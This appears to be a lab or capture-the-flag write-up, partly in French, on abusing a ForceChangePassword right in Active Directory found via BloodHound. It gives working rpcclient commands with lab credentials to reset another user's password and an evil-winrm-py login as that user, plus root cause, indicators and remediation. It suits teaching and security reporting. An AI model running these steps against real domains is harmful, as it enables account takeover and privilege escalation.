---
subtitle: That's not my password
Type of vulnerabilities: DACL Abuse (Discretionary Access Control List), Bad configuration of AD object
author: Menoret Titouan, Hamet Hugo
---
## Executive Summary

L'analyse des relations BloodHound a révélé qu'un compte déjà compromis disposait du droit `ForceChangePassword` sur un second compte. Ce droit a permis de réinitialiser le mot de passe de ce compte sans le connaître, puis d'obtenir un accès administrateur sur une machine du domaine.

### Technical Incident Overview

Abus d'un droit de délégation ACL (ForceChangePassword) identifié via BloodHound entre deux comptes.

### Scope & Methodology

> **Prerequisites :**  
> -> Having done the flag: [A verbose description](A%20verbose%20description.md).

Outils utilisés : BloodHound, rpcclient, evil-winrm-py.

### Attack Chain & Detailed Findings

In BloodHound, we can see this relationship between the users `d.scrip` and `d.toh` :

![\[d.scrip\@HOUNDLABS.EPI\]\(pwn\) \<ForceChangePassword\>-> \[d.toh\@HOUNDLABS.EPI\]](../Screenshots/Pasted%20image%2020261006180037.png)

> Référence technique : https://www.thehacker.recipes/ad/movement/dacl/forcechangepassword

From the credentials we already knew of the `d.scrip` user, we can connect to him using :

```
rpcclient -U PROCYON.HOUNDLABS.EPI/d.scrip%ONeT0uGhP4ssW0rdT0CrAcK! 10.42.0.42
```

Since we have the `ForceChangePassword` permission over `d.toh`, let's change their password inside the `rpcclient` so we can connect to this account.

Account Manipulation: [T1098](https://attack.mitre.org/techniques/T1098/)

```
rpcclient $> setuserinfo2 d.toh 23 NewPassword123!
```

We can then disconnect from the rpcclient and get our flag! ✅

```
evil-winrm-py --ip 10.42.0.106 -u d.toh -p 'NewPassword123!'
PS C:\Users\d.toh> cat Desktop/flag14.txt
```

### Root Cause Analysis

Le compte `d.scrip` avait le droit `ForceChangePassword` sur le compte `d.toh` (mauvaise configuration de délégation ACL), permettant de réinitialiser le mot de passe de `d.toh` sans le connaître.

### Indicators of Compromise

- Compte source : `d.scrip`
- Compte compromis : `d.toh`
- Droit ACL abusé : `ForceChangePassword` (`d.scrip` → `d.toh`)
- Hôte compromis : `PROCYON` (10.42.0.106)

## Impact Analysis

CVSS estimé : critical (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H) 9.9 — escalade de privilèges directe, sans crack de mot de passe.

## Remediation & Recommendations

- Limiter les droits tels que `ForceChangePassword`.
- Détecter les changements de mot de passe suspects.

## Appendices

Pour la capture BloodHound et les commandes `rpcclient`/`evil-winrm-py` : voir blocs ci-dessus, pour la reference technique voir le lien si dessus.